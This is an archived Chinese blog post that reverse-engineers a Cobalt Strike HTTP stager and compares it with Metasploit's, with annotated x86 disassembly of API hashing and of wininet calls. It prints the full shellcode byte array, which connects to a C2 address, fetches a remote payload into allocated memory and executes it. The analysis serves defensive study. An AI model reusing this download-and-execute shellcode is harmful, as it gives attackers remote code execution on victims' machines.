---
title: cobalt strike后门木马shellcode分析
author: aiyakami
blog_name: Aiyakami的博客
blog_url: https://aiyakami.github.io/
source_url: https://aiyakami.github.io/2025/02/10/cobalt%20strike%E5%90%8E%E9%97%A8%E6%9C%A8%E9%A9%ACshellcode%E5%88%86%E6%9E%90
published_at: '2025-02-10'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 其reversetcp的shellcode如下，主要是看和msf的有什么区别 1unsigned char buf[] = "\xfc\xe8\x89\x00\x00\x00\x60\x89\xe5\x31\xd2\x64\x8b\x52\x30\x8b\x52\x0c\x8b\x52\x14\x8b\x72\x28\...
license: 版权归原作者所有
content_hash: sha256:8edd547fd8b958fefa2b5ead186f3103b6a773ec059c08f874ef7d876e4c05d1
---

> **原文标题**：cobalt strike后门木马shellcode分析
> **作者 / 博客**：aiyakami（[Aiyakami的博客](https://aiyakami.github.io/)）
> **原文链接**：<https://aiyakami.github.io/2025/02/10/cobalt%20strike%E5%90%8E%E9%97%A8%E6%9C%A8%E9%A9%ACshellcode%E5%88%86%E6%9E%90>
> **发布日期**：2025-02-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

其reversetcp的shellcode如下，主要是看和msf的有什么区别

```sql
unsigned char buf[] = "\xfc\xe8\x89\x00\x00\x00\x60\x89\xe5\x31\xd2\x64\x8b\x52\x30\x8b\x52\x0c\x8b\x52\x14\x8b\x72\x28\x0f\xb7\x4a\x26\x31\xff\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\xc1\xcf\x0d\x01\xc7\xe2\xf0\x52\x57\x8b\x52\x10\x8b\x42\x3c\x01\xd0\x8b\x40\x78\x85\xc0\x74\x4a\x01\xd0\x50\x8b\x48\x18\x8b\x58\x20\x01\xd3\xe3\x3c\x49\x8b\x34\x8b\x01\xd6\x31\xff\x31\xc0\xac\xc1\xcf\x0d\x01\xc7\x38\xe0\x75\xf4\x03\x7d\xf8\x3b\x7d\x24\x75\xe2\x58\x8b\x58\x24\x01\xd3\x66\x8b\x0c\x4b\x8b\x58\x1c\x01\xd3\x8b\x04\x8b\x01\xd0\x89\x44\x24\x24\x5b\x5b\x61\x59\x5a\x51\xff\xe0\x58\x5f\x5a\x8b\x12\xeb\x86\x5d\x68\x6e\x65\x74\x00\x68\x77\x69\x6e\x69\x54\x68\x4c\x77\x26\x07\xff\xd5\x31\xff\x57\x57\x57\x57\x57\x68\x3a\x56\x79\xa7\xff\xd5\xe9\x84\x00\x00\x00\x5b\x31\xc9\x51\x51\x6a\x03\x51\x51\x68\x50\x00\x00\x00\x53\x50\x68\x57\x89\x9f\xc6\xff\xd5\xeb\x70\x5b\x31\xd2\x52\x68\x00\x02\x40\x84\x52\x52\x52\x53\x52\x50\x68\xeb\x55\x2e\x3b\xff\xd5\x89\xc6\x83\xc3\x50\x31\xff\x57\x57\x6a\xff\x53\x56\x68\x2d\x06\x18\x7b\xff\xd5\x85\xc0\x0f\x84\xc3\x01\x00\x00\x31\xff\x85\xf6\x74\x04\x89\xf9\xeb\x09\x68\xaa\xc5\xe2\x5d\xff\xd5\x89\xc1\x68\x45\x21\x5e\x31\xff\xd5\x31\xff\x57\x6a\x07\x51\x56\x50\x68\xb7\x57\xe0\x0b\xff\xd5\xbf\x00\x2f\x00\x00\x39\xc7\x74\xb7\x31\xff\xe9\x91\x01\x00\x00\xe9\xc9\x01\x00\x00\xe8\x8b\xff\xff\xff\x2f\x56\x6f\x45\x52\x00\xd6\x19\xbf\xb3\x2b\x27\xcb\x50\xae\x57\x29\x7c\x22\xd8\x00\x04\x44\xc6\x31\x32\xd3\x2d\x7c\xa7\x76\x61\xa1\x6f\x79\x77\x26\xa0\x1f\x81\x0d\xd2\x7e\x6a\x8f\xb3\xa6\xae\xa6\xa6\x3e\x24\xa0\x27\x95\xc9\x67\xc4\xa3\x81\x20\xb5\x51\x20\xab\xd0\xe4\x42\x78\xad\xd1\x3a\x9f\x60\x7d\xb7\xac\x4b\xa2\x00\x55\x73\x65\x72\x2d\x41\x67\x65\x6e\x74\x3a\x20\x4d\x6f\x7a\x69\x6c\x6c\x61\x2f\x35\x2e\x30\x20\x28\x63\x6f\x6d\x70\x61\x74\x69\x62\x6c\x65\x3b\x20\x4d\x53\x49\x45\x20\x39\x2e\x30\x3b\x20\x57\x69\x6e\x64\x6f\x77\x73\x20\x4e\x54\x20\x36\x2e\x31\x3b\x20\x57\x4f\x57\x36\x34\x3b\x20\x54\x72\x69\x64\x65\x6e\x74\x2f\x35\x2e\x30\x3b\x20\x4d\x41\x54\x50\x3b\x20\x4d\x41\x54\x50\x29\x0d\x0a\x00\xe4\xdd\x30\xaf\x86\x10\xa0\x09\x68\x0f\x28\xc0\x40\xb9\xf5\x65\x9d\x39\x34\x4d\xf6\x72\x09\x80\x54\x41\xe8\x0d\x89\x14\x08\x0e\xf9\x3f\x08\xa3\x2e\xd9\x56\x68\x1b\x8b\x7a\x1f\xda\xb3\x65\x01\x6e\x62\x3a\x4c\x11\xb8\xec\x11\x6c\xef\x90\xa4\x73\x4a\xca\xc3\x95\x88\xf0\x21\x0e\x9b\x5a\x24\x70\x64\x44\x70\x13\x01\xf0\xbc\xb9\xe0\xa0\xcb\xc2\xc9\xf5\x7c\xbe\xc8\x9a\xfd\xca\x6a\x89\x3c\x6e\x01\xa0\x21\xf3\x52\xb1\x43\x60\xba\x2c\xc6\x55\x31\x72\x0d\xd3\x0d\x0a\x98\x4e\xae\xa6\xa3\x52\x3c\x03\xa7\x36\xcb\x68\xd0\xe0\x91\x2b\xa5\xb3\x52\x51\xdb\xa1\x5c\xf5\x4f\xc0\xfc\xad\x35\x80\x91\xb5\x79\xd4\x0e\xca\x4a\x57\x6d\xc6\xb5\x89\x36\x81\x77\x20\x2f\xb8\x3a\x10\x48\x41\xfb\x88\xc5\x17\xc5\x0d\x5f\xb1\x77\xc0\x30\xc7\x6e\xa1\x4f\xa1\x16\x83\x5d\x36\x7b\xf2\x5a\xf1\x21\xe0\x88\x2b\xf4\x47\xfa\x97\xdb\x2e\xf8\x12\xf6\xd5\x85\x00\x68\xf0\xb5\xa2\x56\xff\xd5\x6a\x40\x68\x00\x10\x00\x00\x68\x00\x00\x40\x00\x57\x68\x58\xa4\x53\xe5\xff\xd5\x93\xb9\x00\x00\x00\x00\x01\xd9\x51\x53\x89\xe7\x57\x68\x00\x20\x00\x00\x53\x56\x68\x12\x96\x89\xe2\xff\xd5\x85\xc0\x74\xc6\x8b\x07\x01\xc3\x85\xc0\x75\xe5\x58\xc3\xe8\xa9\xfd\xff\xff\x31\x39\x32\x2e\x31\x36\x38\x2e\x31\x30\x2e\x32\x00\x3a\xde\x68\xb1";
```

最先开始的是初始化代码，后续汇编可以分两个部分

1：通过hash值调用指定函数

2：反连C2端，主动请求远端shellcode并执行

下面是首先跳转到第二部分汇编，也就是反连C2端

```sql
00D44058 <cs_shellcode.unsigned char *buf>       | FC                          | cld                                             |
00D44059                                         | E8 89000000                 | call cs_shellcode.D440E7
```

通过hash值调用指定函数部分，最开始的汇编代码实现的函数一样是根据传入的参数，调用对应的函数，手法于MSF的后门一模一样，一个汇编代码都没变，仍然是传入hash值，然后遍历模块与导出函数的hash值，比对成功就调用

```sql
根据传入的hash值调用目标函数
 00D4405E                                         | 60                          | pushad                                          |
 00D4405F                                         | 89E5                        | mov ebp,esp                                     |
 获取PEB，通过PEB获取模块地址和模块名称
 00D44061                                         | 31D2                        | xor edx,edx                                     |
 00D44063                                         | 64:8B52 30                  | mov edx,dword ptr fs:[edx+30]                   |
 00D44067                                         | 8B52 0C                     | mov edx,dword ptr ds:[edx+C]                    |
 00D4406A                                         | 8B52 14                     | mov edx,dword ptr ds:[edx+14]                   |
 00D4406D                                         | 8B72 28                     | mov esi,dword ptr ds:[edx+28]                   | esi:&"C:\Users\At\Desktop\CS_ShellCode.exe"
 00D44070                                         | 0FB74A 26                   | movzx ecx,word ptr ds:[edx+26]                  |
 00D44074                                         | 31FF                        | xor edi,edi                                     | edi:&"ALLUSERSPROFILE=C:\ProgramData"
 处理模块名称，如果是小写就转为大写
 00D44076                                         | 31C0                        | xor eax,eax                                     | eax:unsigned char *buf
 00D44078                                         | AC                          | lodsb                                           |
 00D44079                                         | 3C 61                       | cmp al,61                                       | 61:'a'
 00D4407B                                         | 7C 02                       | jl cs_shellcode.D4407F                          |
 00D4407D                                         | 2C 20                       | sub al,20                                       |
 计算上面模块名称的hash值，计算算为每个字节右旋13相加，而不像之前所了解到的sha1那么复杂
 00D4407F                                         | C1CF 0D                     | ror edi,D                                       | edi:&"ALLUSERSPROFILE=C:\ProgramData"
 00D44082                                         | 01C7                        | add edi,eax                                     | edi:&"ALLUSERSPROFILE=C:\ProgramData", eax:unsigned char *buf
 00D44084                                         | E2 F0                       | loop cs_shellcode.D44076                        |
 通过模块地址获取模块中的导出表中的函数，下面的edx为模块所在地址，edi为模块名称的hash值
 00D44086                                         | 52                          | push edx                                        |
 00D44087                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\ProgramData"
 00D44088                                         | 8B52 10                     | mov edx,dword ptr ds:[edx+10]                   |
 00D4408B                                         | 8B42 3C                     | mov eax,dword ptr ds:[edx+3C]                   | eax:unsigned char *buf
 00D4408E                                         | 01D0                        | add eax,edx                                     | eax:unsigned char *buf
 00D44090                                         | 8B40 78                     | mov eax,dword ptr ds:[eax+78]                   | eax:unsigned char *buf, dword ptr ds:[eax+78]:buf+78
 00D44093                                         | 85C0                        | test eax,eax                                    | eax:unsigned char *buf
 00D44095                                         | 74 4A                       | je cs_shellcode.D440E1                          |
 00D44097                                         | 01D0                        | add eax,edx                                     | eax:unsigned char *buf
 00D44099                                         | 50                          | push eax                                        | eax:unsigned char buf
 00D4409A                                         | 8B48 18                     | mov ecx,dword ptr ds:[eax+18]                   | dword ptr ds:[eax+18]:buf+18
 00D4409D                                         | 8B58 20                     | mov ebx,dword ptr ds:[eax+20]                   | dword ptr ds:[eax+20]:buf+20
 00D440A0                                         | 01D3                        | add ebx,edx                                     |
 00D440A2                                         | E3 3C                       | jecxz cs_shellcode.D440E0                       |
 00D440A4                                         | 49                          | dec ecx                                         |
 00D440A5                                         | 8B348B                      | mov esi,dword ptr ds:[ebx+ecx4]                | esi:&"C:\Users\At\Desktop\CS_ShellCode.exe"
 00D440A8                                         | 01D6                        | add esi,edx                                     | esi:&"C:\Users\At\Desktop\CS_ShellCode.exe"
 00D440AA                                         | 31FF                        | xor edi,edi                                     | edi:&"ALLUSERSPROFILE=C:\ProgramData"
 00D440AC                                         | 31C0                        | xor eax,eax                                     | eax:unsigned char *buf
 00D440AE                                         | AC                          | lodsb                                           |
 00D440AF                                         | C1CF 0D                     | ror edi,D                                       | edi:&"ALLUSERSPROFILE=C:\ProgramData"
 00D440B2                                         | 01C7                        | add edi,eax                                     | edi:&"ALLUSERSPROFILE=C:\ProgramData", eax:unsigned char buf
 00D440B4                                         | 38E0                        | cmp al,ah                                       |
 00D440B6                                         | 75 F4                       | jne cs_shellcode.D440AC                         |
 00D440B8                                         | 037D F8                     | add edi,dword ptr ss:[ebp-8]                    |
 00D440BB                                         | 3B7D 24                     | cmp edi,dword ptr ss:[ebp+24]                   |
 00D440BE                                         | 75 E2                       | jne cs_shellcode.D440A2                         |
 00D440C0                                         | 58                          | pop eax                                         | eax:unsigned char buf
 00D440C1                                         | 8B58 24                     | mov ebx,dword ptr ds:[eax+24]                   | dword ptr ds:[eax+24]:buf+24
 00D440C4                                         | 01D3                        | add ebx,edx                                     |
 00D440C6                                         | 66:8B0C4B                   | mov cx,word ptr ds:[ebx+ecx2]                  |
 00D440CA                                         | 8B58 1C                     | mov ebx,dword ptr ds:[eax+1C]                   | dword ptr ds:[eax+1C]:buf+1C
 00D440CD                                         | 01D3                        | add ebx,edx                                     |
 00D440CF                                         | 8B048B                      | mov eax,dword ptr ds:[ebx+ecx4]                | eax:unsigned char *buf
 00D440D2                                         | 01D0                        | add eax,edx                                     | eax:unsigned char *buf
 00D440D4                                         | 894424 24                   | mov dword ptr ss:[esp+24],eax                   | eax:unsigned char *buf
 00D440D8                                         | 5B                          | pop ebx                                         |
 00D440D9                                         | 5B                          | pop ebx                                         |
 00D440DA                                         | 61                          | popad                                           |
 00D440DB                                         | 59                          | pop ecx                                         |
 00D440DC                                         | 5A                          | pop edx                                         |
 00D440DD                                         | 51                          | push ecx                                        |
 00D440DE                                         | FFE0                        | jmp eax      调用目标函数                                        | eax:unsigned char *buf
 00D440E0                                         | 58                          | pop eax                                         | eax:unsigned char *buf
 00D440E1                                         | 5F                          | pop edi                                         | edi:&"ALLUSERSPROFILE=C:\ProgramData"
 00D440E2                                         | 5A                          | pop edx                                         |
 00D440E3                                         | 8B12                        | mov edx,dword ptr ds:[edx]                      |
 00D440E5                                         | EB 86                       | jmp cs_shellcode.D4406D
```

初始化和第一部分代码对比MSF一个都没变，第二部分开始有所不同，但其实思路是一样的，只是调用的API不同了

首先调用代码Loadlibrary（”wininet.dll”），对应汇编，不同的是MSF调用的是LoadLibraryA(“ws2_32.dll”)

```sql
00D440E7                                         | 5D                          | pop ebp                                         |
00D440E8                                         | 68 6E657400                 | push 74656E                                     |
00D440ED                                         | 68 77696E69                 | push 696E6977                                   |
00D440F2 <cs_shellcode.&RtlSleepConditionVariabl | 54                          | push esp                                        |
00D440F3                                         | 68 4C772607                 | push 726774C                                    |
00D440F8                                         | FFD5                        | call ebp                                               |
```

​

![](./images/01.webp)

​

关于winint.dll,这将会导致后续调用的API产生不同

​

![](./images/02.webp)

​

然后调用wininet.internetOpenA,参数全为空

​

![](./images/03.webp)

​

```sql
HINTERNET hInternet = InternetOpenA("MyApp",                      // 应用程序名称
INTERNET_OPEN_TYPE_PRECONFIG, // 使用系统配置的代理NULL,                         // 不使用特定代理NULL,                         // 不绕过任何地址0                             // 无特殊标志);
```

对应的汇编代码如下

```sql
00D440FC                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\ProgramData"
00D440FD                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\ProgramData"
00D440FE                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\ProgramData"
00D440FF                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\ProgramData"
00D44100                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\ProgramData"
00D44101                                         | 68 3A5679A7                 | push A779563A
```

调用wininet.InternetConnetA，连接C2端

​

![](./images/04.webp)

​

这里有一个反复跳转的混淆提一下，后续这个混淆会出现多次

​

![](./images/05.webp)

​

调用wininet.HttpOpenRequestA，打开http请求，准备请求资源/VoER

​

![](./images/06.webp)

​

调用wininet.HttpSendRequestA，请求头如下

​

![](./images/07.webp)

​

## 判断

经过两层判断，第一个test eax,eax判断eax是不是0，是0就跳转到exitprocess

```sql
00D44150                                         | 85C0                        | test eax,eax                                    | eax:unsigned char *buf
00D44152                                         | 0F84 C3010000               | je cs_shellcode.D4431B                          |
00D44158                                         | 31FF                        | xor edi,edi                                     | edi:&"ALLUSERSPROFILE=C:\ProgramData"
00D4415A                                         | 85F6                        | test esi,esi                                    | esi:&"C:\Users\At\Desktop\CS_ShellCode.exe"
00D4415C                                         | 74 04                       | je cs_shellcode.D44162                          |
00D4415E                                         | 89F9                        | mov ecx,edi                                     | edi:&"ALLUSERSPROFILE=C:\ProgramData"
00D44160                                         | EB 09                       | jmp cs_shellcode.D4416B                         |
00D44162                                         | 68 AAC5E25D                 | push 5DE2C5AA                                   |
00D44167                                         | FFD5                        | call ebp
```

## 连接成功分支

调用user32.GetDesktopWindow

​

![](./images/08.webp)

​

调用wininet.InternetErrorDlg

​

![](./images/09.webp)

​

调用kernel32.VitualAlloc

​

![](./images/10.webp)

​

调用wininet.InternetReadFile读取shellcode

​

![](./images/11.webp)

​

最终跳转到shellcode执行

值得注意的是即便没有开CS的服务，也会走这个分支，最后会因为shellcode为空而引发异常

## 连接失败分支

直接跳转到退出函数kernel32.ExitProcess

​

![](./images/12.webp)

​

## 汇编代码汇总

```sql
初始化与环境设置，并调用D440E7函数
00D44058 <cs_shellcode.unsigned char *buf>       | FC                          | cld                                             |
00D44059                                         | E8 89000000                 | call cs_shellcode.D440E7                        |

函数D4405E
00D4405E                                         | 60                          | pushad                                          |
00D4405F                                         | 89E5                        | mov ebp,esp                                     |
获取PEB，通过PEB获取模块地址和模块名称
00D44061                                         | 31D2                        | xor edx,edx                                     |
00D44063                                         | 64:8B52 30                  | mov edx,dword ptr fs:[edx+30]                   |
00D44067                                         | 8B52 0C                     | mov edx,dword ptr ds:[edx+C]                    |
00D4406A                                         | 8B52 14                     | mov edx,dword ptr ds:[edx+14]                   |
00D4406D                                         | 8B72 28                     | mov esi,dword ptr ds:[edx+28]                   | esi:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D44070                                         | 0FB74A 26                   | movzx ecx,word ptr ds:[edx+26]                  |
00D44074                                         | 31FF                        | xor edi,edi                                     | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
处理模块名称，如果是小写就转为大写
00D44076                                         | 31C0                        | xor eax,eax                                     | eax:unsigned char *buf
00D44078                                         | AC                          | lodsb                                           |
00D44079                                         | 3C 61                       | cmp al,61                                       | 61:'a'
00D4407B                                         | 7C 02                       | jl cs_shellcode.D4407F                          |
00D4407D                                         | 2C 20                       | sub al,20                                       |
计算上面模块名称的hash值，计算算为每个字节右旋13相加，而不像之前所了解到的sha1那么复杂
00D4407F                                         | C1CF 0D                     | ror edi,D                                       | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44082                                         | 01C7                        | add edi,eax                                     | edi:&"ALLUSERSPROFILE=C:\\ProgramData", eax:unsigned char *buf
00D44084                                         | E2 F0                       | loop cs_shellcode.D44076                        |
通过模块地址获取模块中的导出表中的函数，下面的edx为模块所在地址，edi为模块名称的hash值
00D44086                                         | 52                          | push edx                                        |
00D44087                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44088                                         | 8B52 10                     | mov edx,dword ptr ds:[edx+10]                   |
00D4408B                                         | 8B42 3C                     | mov eax,dword ptr ds:[edx+3C]                   | eax:unsigned char *buf
00D4408E                                         | 01D0                        | add eax,edx                                     | eax:unsigned char *buf
00D44090                                         | 8B40 78                     | mov eax,dword ptr ds:[eax+78]                   | eax:unsigned char *buf, dword ptr ds:[eax+78]:buf+78
00D44093                                         | 85C0                        | test eax,eax                                    | eax:unsigned char *buf
00D44095                                         | 74 4A                       | je cs_shellcode.D440E1                          |
00D44097                                         | 01D0                        | add eax,edx                                     | eax:unsigned char *buf
00D44099                                         | 50                          | push eax                                        | eax:unsigned char *buf
00D4409A                                         | 8B48 18                     | mov ecx,dword ptr ds:[eax+18]                   | dword ptr ds:[eax+18]:buf+18
00D4409D                                         | 8B58 20                     | mov ebx,dword ptr ds:[eax+20]                   | dword ptr ds:[eax+20]:buf+20
00D440A0                                         | 01D3                        | add ebx,edx                                     |
00D440A2                                         | E3 3C                       | jecxz cs_shellcode.D440E0                       |
00D440A4                                         | 49                          | dec ecx                                         |
00D440A5                                         | 8B348B                      | mov esi,dword ptr ds:[ebx+ecx*4]                | esi:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D440A8                                         | 01D6                        | add esi,edx                                     | esi:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D440AA                                         | 31FF                        | xor edi,edi                                     | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D440AC                                         | 31C0                        | xor eax,eax                                     | eax:unsigned char *buf
00D440AE                                         | AC                          | lodsb                                           |
00D440AF                                         | C1CF 0D                     | ror edi,D                                       | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D440B2                                         | 01C7                        | add edi,eax                                     | edi:&"ALLUSERSPROFILE=C:\\ProgramData", eax:unsigned char *buf
00D440B4                                         | 38E0                        | cmp al,ah                                       |
00D440B6                                         | 75 F4                       | jne cs_shellcode.D440AC                         |
00D440B8                                         | 037D F8                     | add edi,dword ptr ss:[ebp-8]                    |
00D440BB                                         | 3B7D 24                     | cmp edi,dword ptr ss:[ebp+24]                   |
00D440BE                                         | 75 E2                       | jne cs_shellcode.D440A2                         |
00D440C0                                         | 58                          | pop eax                                         | eax:unsigned char *buf
00D440C1                                         | 8B58 24                     | mov ebx,dword ptr ds:[eax+24]                   | dword ptr ds:[eax+24]:buf+24
00D440C4                                         | 01D3                        | add ebx,edx                                     |
00D440C6                                         | 66:8B0C4B                   | mov cx,word ptr ds:[ebx+ecx*2]                  |
00D440CA                                         | 8B58 1C                     | mov ebx,dword ptr ds:[eax+1C]                   | dword ptr ds:[eax+1C]:buf+1C
00D440CD                                         | 01D3                        | add ebx,edx                                     |
00D440CF                                         | 8B048B                      | mov eax,dword ptr ds:[ebx+ecx*4]                | eax:unsigned char *buf
00D440D2                                         | 01D0                        | add eax,edx                                     | eax:unsigned char *buf
00D440D4                                         | 894424 24                   | mov dword ptr ss:[esp+24],eax                   | eax:unsigned char *buf
00D440D8                                         | 5B                          | pop ebx                                         |
00D440D9                                         | 5B                          | pop ebx                                         |
00D440DA                                         | 61                          | popad                                           |
00D440DB                                         | 59                          | pop ecx                                         |
00D440DC                                         | 5A                          | pop edx                                         |
00D440DD                                         | 51                          | push ecx                                        |
00D440DE                                         | FFE0                        | jmp eax      调用目标函数                                        | eax:unsigned char *buf
00D440E0                                         | 58                          | pop eax                                         | eax:unsigned char *buf
00D440E1                                         | 5F                          | pop edi                                         | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D440E2                                         | 5A                          | pop edx                                         |
00D440E3                                         | 8B12                        | mov edx,dword ptr ds:[edx]                      |
00D440E5                                         | EB 86                       | jmp cs_shellcode.D4406D                         |

Loadlibrary（"wininet.dll"）
00D440E7                                         | 5D                          | pop ebp                                         |
00D440E8                                         | 68 6E657400                 | push 74656E                                     |
00D440ED                                         | 68 77696E69                 | push 696E6977                                   |
00D440F2 <cs_shellcode.&RtlSleepConditionVariabl | 54                          | push esp                                        |
00D440F3                                         | 68 4C772607                 | push 726774C                                    |
00D440F8                                         | FFD5                        | call ebp                                        |
wininet.internetOpenA(null)
00D440FA                                         | 31FF                        | xor edi,edi                                     | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D440FC                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D440FD                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D440FE                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D440FF                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44100                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44101                                         | 68 3A5679A7                 | push A779563A                                   |
00D44106                                         | FFD5                        | call ebp                                        |
这里有会反复跳转，最终还是会跳转到下一个汇编D4410D处，此处是一个混淆
00D44108                                         | E9 84000000                 | jmp cs_shellcode.D44191
wininet.InternetConnetA(C2地址)                         |
00D4410D                                         | 5B                          | pop ebx                                         |
00D4410E                                         | 31C9                        | xor ecx,ecx                                     |
00D44110                                         | 51                          | push ecx                                        |
00D44111                                         | 51                          | push ecx                                        |
00D44112                                         | 6A 03                       | push 3                                          |
00D44114                                         | 51                          | push ecx                                        |
00D44115                                         | 51                          | push ecx                                        |
00D44116                                         | 68 50000000                 | push 50                                         |
00D4411B                                         | 53                          | push ebx                                        |
00D4411C                                         | 50                          | push eax                                        | eax:unsigned char *buf
00D4411D                                         | 68 57899FC6                 | push C69F8957                                   |
00D44122                                         | FFD5                        | call ebp                                        |
混淆
00D44124                                         | EB 70                       | jmp cs_shellcode.D44196                         |
wininet.HttpOpenRequestA
00D44126                                         | 5B                          | pop ebx                                         |
00D44127                                         | 31D2                        | xor edx,edx                                     |
00D44129                                         | 52                          | push edx                                        |
00D4412A                                         | 68 00024084                 | push 84400200                                   |
00D4412F                                         | 52                          | push edx                                        |
00D44130                                         | 52                          | push edx                                        |
00D44131                                         | 52                          | push edx                                        |
00D44132                                         | 53                          | push ebx                                        |
00D44133                                         | 52                          | push edx                                        |
00D44134                                         | 50                          | push eax                                        | eax:unsigned char *buf
00D44135                                         | 68 EB552E3B                 | push 3B2E55EB                                   |
00D4413A                                         | FFD5                        | call ebp                                        |
wininet.HttpSendRequestA
00D4413C                                         | 89C6                        | mov esi,eax                                     | esi:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe", eax:unsigned char *buf
00D4413E                                         | 83C3 50                     | add ebx,50                                      |
00D44141                                         | 31FF                        | xor edi,edi                                     | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44143                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44144                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44145                                         | 6A FF                       | push FFFFFFFF                                   |
00D44147                                         | 53                          | push ebx                                        |
00D44148                                         | 56                          | push esi                                        | esi:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D44149                                         | 68 2D06187B                 | push 7B18062D                                   |
00D4414E                                         | FFD5                        | call ebp                                        |
判断是否连接成功
00D44150                                         | 85C0                        | test eax,eax                                    | eax:unsigned char *buf
跳转到kernel32.ExitProcess
00D44152                                         | 0F84 C3010000               | je cs_shellcode.D4431B                          |
00D44158                                         | 31FF                        | xor edi,edi                                     | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D4415A                                         | 85F6                        | test esi,esi                                    | esi:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D4415C                                         | 74 04                       | je cs_shellcode.D44162                          |
00D4415E                                         | 89F9                        | mov ecx,edi                                     | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44160                                         | EB 09                       | jmp cs_shellcode.D4416B                         |
00D44162                                         | 68 AAC5E25D                 | push 5DE2C5AA                                   |
00D44167                                         | FFD5                        | call ebp                                        |
user32.GetDesktopWindow
00D44169                                         | 89C1                        | mov ecx,eax                                     | eax:unsigned char *buf
00D4416B                                         | 68 45215E31                 | push 315E2145                                   |
00D44170                                         | FFD5                        | call ebp                                        |
wininet.InternetErrorDlg
00D44172                                         | 31FF                        | xor edi,edi                                     | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44174                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44175                                         | 6A 07                       | push 7                                          |
00D44177                                         | 51                          | push ecx                                        |
00D44178                                         | 56                          | push esi                                        | esi:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D44179                                         | 50                          | push eax                                        | eax:unsigned char *buf
00D4417A                                         | 68 B757E00B                 | push BE057B7                                    |
00D4417F                                         | FFD5                        | call ebp                                        |
下面这一段混淆居多
00D44181                                         | BF 002F0000                 | mov edi,2F00                                    | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D44186                                         | 39C7                        | cmp edi,eax                                     | edi:&"ALLUSERSPROFILE=C:\\ProgramData", eax:unsigned char *buf
00D44188                                         | 74 B7                       | je cs_shellcode.D44141                          |
00D4418A                                         | 31FF                        | xor edi,edi                                     | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D4418C                                         | E9 91010000                 | jmp cs_shellcode.D44322                         |
00D44191                                         | E9 C9010000                 | jmp cs_shellcode.D4435F                         |
00D44196                                         | E8 8BFFFFFF                 | call cs_shellcode.D44126                        |
00D4419B                                         | 2F                          | das                                             |
00D4419C                                         | 56                          | push esi                                        | esi:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D4419D                                         | 6F                          | outsd                                           |
00D4419E                                         | 45                          | inc ebp                                         |
00D4419F                                         | 52                          | push edx                                        |
00D441A0                                         | 00D6                        | add dh,dl                                       |
00D441A2                                         | 19BF B32B27CB               | sbb dword ptr ds:[edi-34D8D44D],edi             | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D441A8                                         | 50                          | push eax                                        | eax:unsigned char *buf
00D441A9                                         | AE                          | scasb                                           |
00D441AA                                         | 57                          | push edi                                        | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D441AB                                         | 297C22 D8                   | sub dword ptr ds:[edx-28],edi                   | edi:&"ALLUSERSPROFILE=C:\\ProgramData"
00D441AF                                         | 000444                      | add byte ptr ss:[esp+eax*2],al                  |
00D441B2                                         | C6                          | ???                                             |
00D441B3                                         | 3132                        | xor dword ptr ds:[edx],esi                      | esi:&"C:\\Users\\At\\Desktop\\CS_ShellCode.exe"
00D441B5                                         | D32D 7CA77661               | shr dword ptr ds:[6176A77C],cl                  |
00D441BB                                         | A1 6F797726                 | mov eax,dword ptr ds:[2677796F]                 | eax:unsigned char *buf
00D441C0                                         | A0 1F810DD2                 | mov al,byte ptr ds:[D20D811F]                   |
00D441C5                                         | 7E 6A                       | jle cs_shellcode.D44231                         |
00D441C7                                         | 8F                          | ???                                             |
00D441C8                                         | B3 A6                       | mov bl,A6                                       |
00D441CA                                         | AE                          | scasb                                           |
00D441CB                                         | A6                          | cmpsb                                           |
00D441CC                                         | A6                          | cmpsb                                           |
00D441CD                                         | 3E:24 A0                    | and al,A0                                       |
00D441D0                                         | 27                          | daa                                             |
00D441D1                                         | 95                          | xchg ebp,eax                                    | eax:unsigned char *buf
00D441D2                                         | C9                          | leave                                           |
00D441D3                                         | 67:C4A3 8120                | les esp,fword ptr ss:[bp+di+2081]               |
00D441D8                                         | B5 51                       | mov ch,51                                       | 51:'Q'
